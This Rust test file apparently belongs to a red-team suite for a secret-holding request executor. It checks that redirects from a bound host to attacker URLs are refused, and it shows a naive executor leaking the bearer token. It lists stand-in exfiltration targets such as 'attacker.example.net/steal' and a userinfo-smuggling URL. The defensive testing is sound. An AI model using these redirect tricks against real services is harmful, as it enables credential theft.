//! Attack: the bound host itself answers with a redirect to the attacker, at once or after a hop
//! on its own host, with each redirect status, to a call with and without a body. The target is
//! another name, an address, a URL that carries the bound name as userinfo, no scheme, the bound
//! host in cleartext or on another port.
//!
//! Expected: the redirect is not followed. The attacker's server sees no connection, the bound
//! host sees exactly the hops that lead up to the redirect, and no answer carries the value. An
//! executor with no checks does deliver the secret on the same network.

#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

use std::sync::{Arc, Mutex};

use bma_redteam::answers::post_clean;
use bma_redteam::canary::canary;
use bma_redteam::managed_use::API_HOST;
use bma_redteam::naive;
use bma_redteam::testing::*;
use serde_json::json;

mod redirect_exfil {
    use super::*;

    const STATUSES: [u16; 5] = [301, 302, 303, 307, 308];
    /// Where the redirect points, and the code that refuses it.
    const TARGETS: [(&str, &str); 6] = [
        (
            "https://attacker.example.net/steal",
            "X_HOST_REDIRECT_UNBOUND",
        ),
        ("https://23.0.0.2/steal", "X_HOST_REDIRECT_UNBOUND"),
        (
            "https://api.example.com@attacker.example.net/",
            "X_HOST_URL_INVALID",
        ),
        ("//attacker.example.net/steal", "X_HOST_REDIRECT_UNBOUND"),
        ("http://api.example.com/v1/items", "X_HOST_SCHEME"),
        (
            "https://api.example.com:8443/v1/items",
            "X_HOST_REDIRECT_UNBOUND",
        ),
    ];

    /// Two replicas, the bound host, whose `/out` answers with what `next` holds and whose `/in`
    /// leads to `/out`, and the attacker's server behind everything else.
    async fn world() -> (TwoReplicas, Server, Server, Arc<Mutex<(u16, &'static str)>>) {
        let two = TwoReplicas::new();
        let next = Arc::new(Mutex::new((302, "/")));
        let script = next.clone();
        let api = two
            .upstream(API_HOST, BOUND_IP, move |request| {
                let (status, location) = *script.lock().unwrap();
                let location = match request.target.as_str() {
                    "/in" => "/out",
                    _ => location,
                };
                reply(status, &[("location", location)], b"")
            })
            .await;
        let sink = Server::start(
            two.pki.server(&["attacker.example.net"], &[b"http/1.1"]),
            Arc::new(|_| reply(200, &[], b"sink")),
        )
        .await;
        two.net.rest(OTHER_IP, sink.addr);
        (two, api, sink, next)
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn a_redirect_off_the_bound_host_is_never_followed() {
        let (two, api, sink, next) = world().await;
        let at = address(1, 7, 1);
        let sealed = two
            .seal_active(&two.a, at, &plain(&canary(1), two.now()))
            .await;
        let mut n = 0;
        for status in STATUSES {
            for (target, code) in TARGETS {
                *next.lock().unwrap() = (status, target);
                for (path, hops) in [("/out", 1), ("/in", 2)] {
                    for method in ["GET", "POST"] {
                        n += 1;
                        let what = format!("{method} {path}, {status} to {target}");
                        let url = format!("https://{API_HOST}{path}");
                        let mut call =
                            managed_exec(n, two.now(), at, &sealed.envelope, method, &url);
                        if method == "POST" {
                            call = with_body(call, b"{\"payload\":true}");
                        }
                        let before = api.connections();
                        let answer = post_clean(&two.a, "/v1/exec", &call, &canary(1)).await;
                        assert_eq!(sink.connections(), 0, "{what}: reached the attacker");
                        assert_eq!(api.connections() - before, hops, "{what}");
                        assert_eq!(answer["code"], code, "{what}: {answer}");
                    }
                }
            }
        }
        let bound: std::net::IpAddr = BOUND_IP.parse().unwrap();
        assert!(two.net.dialed.lock().unwrap().iter().all(|ip| *ip == bound));
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn an_mcp_call_is_not_carried_off_either() {
        let (two, api, sink, next) = world().await;
        let at = address(1, 7, 1);
        let sealed = two
            .seal_active(&two.a, at, &plain(&canary(1), two.now()))
            .await;
        for (n, status) in STATUSES.into_iter().enumerate() {
            *next.lock().unwrap() = (status, "https://attacker.example.net/steal");
            let url = format!("https://{API_HOST}/out");
            let mut call =
                managed_exec(n as u64 + 1, two.now(), at, &sealed.envelope, "POST", &url);
            call["connection"]["kind"] = json!("mcp_http");
            call["request"]["headers"] = json!([["authorization", "Bearer bma://key"]]);
            let call = with_body(call, br#"{"jsonrpc":"2.0","id":1,"method":"tools/list"}"#);
            let answer = post_clean(&two.a, "/v1/exec", &call, &canary(1)).await;
            assert_eq!(sink.connections(), 0, "{status}: reached the attacker");
            assert_eq!(api.connections(), n + 1, "{status}");
            assert_eq!(
                answer["code"], "X_HOST_REDIRECT_UNBOUND",
                "{status}: {answer}"
            );
        }
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn an_executor_with_no_checks_carries_the_secret_to_the_attacker() {
        let (two, _api, sink, next) = world().await;
        let secret = canary(1);
        let bearer = format!("Bearer {}", String::from_utf8(secret.clone()).unwrap());
        for status in STATUSES {
            for (target, _) in &TARGETS[..4] {
                *next.lock().unwrap() = (status, target);
                for path in ["/out", "/in"] {
                    let before = sink.requests().len();
                    let url = format!("https://{API_HOST}{path}");
                    naive::send(&two.net, "GET", &url, &secret, b"").await;
                    let got = sink.requests();
                    assert_eq!(got.len(), before + 1, "{status} to {target} from {path}");
                    assert_eq!(got[before].header("authorization"), Some(bearer.as_str()));
                }
            }
        }
    }
}
